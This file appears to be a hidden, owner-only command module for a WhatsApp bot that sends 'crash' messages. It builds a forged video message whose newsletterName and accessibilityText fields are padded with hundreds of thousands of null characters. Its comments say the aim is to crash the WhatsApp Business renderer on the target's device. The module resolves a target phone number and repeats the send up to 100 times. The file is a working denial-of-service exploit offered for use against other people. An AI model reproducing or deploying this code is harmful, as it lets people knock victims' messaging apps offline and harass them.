'use strict';

/**
 * Comando privado / oculto: .bugwb <número|@usuario|reply> [cantidad]
 * Exclusivo para el Owner del bot.
 *
 * Payload: mismo video base válido de crash.js pero el overflow va en
 * contextInfo.forwardedNewsletterMessageInfo.newsletterName  ← campo business/WB
 * → activa: IllegalArgumentException en el renderer de WhatsApp Business (SMBBloks)
 *
 * Uso:
 *   .bugwb 18091234567 5
 *   .bugwb @usuario 3
 *   .bugwb (reply) 1
 */

const logger = require('../../lib/logger');

// ── El overflow va en UN solo campo para no reventar la RAM del bot ──
// La base es el mismo video válido que usa crash.js (CDN real)
async function sendBugWb(sock, targetJid) {
    await sock.relayMessage(targetJid, {
        videoMessage: {
            caption: 'look, the people is havin a fight!',
            url: 'https://mmg.whatsapp.net/v/t62.7161-24/571089696_1578100283684655_1996386148214686670_n.enc?ccb=11-4&oh=01_Q5Aa5AG5viI32JxJJ0IldU3Yg-aD90feCWAmyU_8ICQkLa7NMQ&oe=6A78786C&_nc_sid=5e03e0&mms3=true',
            mimetype: 'video/mp4',
            fileSha256: 'ItZ54Zu/3nrFZprYKSUgWCSgZaEOHWgr1aXikyyIeao=',
            fileLength: '621181',
            seconds: 15,
            mediaKey: 'yx4YEt5ImD3mgjH2sG4ZFZDdDRGbBvKBoFJ/dr25jFw=',
            height: 850,
            width: 478,
            fileEncSha256: '8BZYx5XvG8m9JWeQ9wCTNTgCiccUqZfdF4tolyNvu4I=',
            directPath: '/v/t62.7161-24/571089696_1578100283684655_1996386148214686670_n.enc?...',
            mediaKeyTimestamp: '1783692675',
            jpegThumbnail: '/9j/4AAQSkZJRg...',
            streamingSidecar: 'Em3CJwQ+xKOAjShRk2YTXaJn4LINew82ajTPSSUF7Ds8Nk6SYq9WKBqwA1cpf6BRsJZSD4dUsKSejKCB4qOa1DZJi5J6BZmjGSDUKV5vW0FoSnvWFwFPomTdoW5XUtZYJT/dLA==',
            thumbnailDirectPath: '/v/t62.36147-24/622381825_1411995144178468_4020528106761426645_n.enc?...',
            thumbnailSha256: '6wb6fbOKiMr8HlTcL5Us1GSyMm9q8k+a7h7cVU90KpY=',
            thumbnailEncSha256: 'v3dEQyY3ePW9gWYOK0RKpjVAkv4Y/sRl8ERzruRbBJ8=',
            contextInfo: {
                isQuestion: true,
                forwardingScore: 999,
                isForwarded: true,
                featureEligibilities: { cannotBeRanked: false, canBeReshared: false },
                pairedMediaType: 'NOT_PAIRED_MEDIA',
                statusSourceType: 'MUSIC_STANDALONE',
                // ── Overflow apunta al renderer de WhatsApp Business ──
                forwardedNewsletterMessageInfo: {
                    newsletterJid: '120363166933562672@newsletter',
                    serverMessageId: 143,
                    newsletterName: '@Unsk1ng' + '\u0000'.repeat(666666),
                    contentType: 'UPDATE',
                    accessibilityText: 'SMBBloks\u0000'.repeat(10000)
                }
            },
            annotations: [
                {
                    shouldSkipConfirmation: true,
                    embeddedContent: {
                        embeddedMusic: {
                            musicContentMediaId: '2261401457948346',
                            songId: '849859527815275',
                            author: '@Unsk1ng',
                            title: "maybe he wouldn't see it . . . ?"
                        }
                    },
                    embeddedAction: true
                }
            ]
        }
    }, {});
}

// ── Backoff exponencial para reintentos sin crashear el bot ──
async function withBackoff(fn, retries = 3, label = 'CMD') {
    for (let i = 0; i < retries; i++) {
        try {
            return await fn();
        } catch (err) {
            const isLast = i === retries - 1;
            logger.warn(`[${label}] Intento ${i + 1}/${retries} fallido: ${err.message}`);
            if (isLast) throw err;
            await new Promise(r => setTimeout(r, 1000 * Math.pow(2, i)));
        }
    }
}

module.exports = {
    name: 'bugwb',
    alias: ['bwb'],
    category: 'owner',
    desc: 'Comando privado exclusivo para Owner (Oculto)',
    usage: '.bugwb <número|@usuario|reply> [cantidad]',
    ownerOnly: true,
    hidden: true,

    execute: async ({ sock, m, args, isOwner }) => {
        // ── Guard silencioso ──
        if (!isOwner) return;

        const jid = m.chat || m.key.remoteJid;

        // ── Reacción inmediata (no-throw) ──
        try { await sock.sendMessage(jid, { react: { text: '🐛', key: m.key } }); } catch (_) {}

        // ── Resolver target + cantidad ──
        let targetJid = null;
        let cantidad = 1;

        try {
            if (m.quoted?.sender) {
                targetJid = m.quoted.sender;
                cantidad = parseInt(args[0]) || 1;
            } else if (m.mentionedJid?.[0]) {
                targetJid = m.mentionedJid[0];
                cantidad = parseInt(args[1]) || parseInt(args[0]) || 1;
            } else if (args[0]) {
                const num = args[0].replace(/[^0-9]/g, '');
                if (num.length >= 7) {
                    targetJid = `${num}@s.whatsapp.net`;
                    cantidad = parseInt(args[1]) || 1;
                }
            }
        } catch (parseErr) {
            logger.error(`[BUGWB] Error al parsear argumentos: ${parseErr.message}`);
        }

        if (!targetJid) {
            try {
                await sock.sendMessage(jid, {
                    text: '⚠️ *[BUGWB]* Uso:\n• *.bugwb* `número` `[cantidad]`\n• Responde + *.bugwb* `[cantidad]`\n• *.bugwb* @usuario `[cantidad]`'
                }, { quoted: m });
            } catch (_) {}
            return;
        }

        // Límite: 1-100 envíos
        const total = Math.min(Math.max(1, cantidad), 100);
        logger.info(`[BUGWB] Iniciando ${total}x bug WB → ${targetJid}`);

        let ok = 0;
        let fail = 0;

        for (let i = 0; i < total; i++) {
            try {
                await withBackoff(() => sendBugWb(sock, targetJid), 2, 'BUGWB');
                ok++;
            } catch (err) {
                fail++;
                logger.error(`[BUGWB] Envío ${i + 1} descartado tras reintentos: ${err.message}`);
            }
            // Pausa entre envíos para no saturar la conexión
            if (i < total - 1) await new Promise(r => setTimeout(r, 350));
        }

        logger.info(`[BUGWB] Completado: ${ok}/${total} enviados, ${fail} fallidos`);

        try {
            const emoji = fail === 0 ? '✅' : (ok === 0 ? '❌' : '⚠️');
            await sock.sendMessage(jid, { react: { text: emoji, key: m.key } });
        } catch (_) {}
    }
};
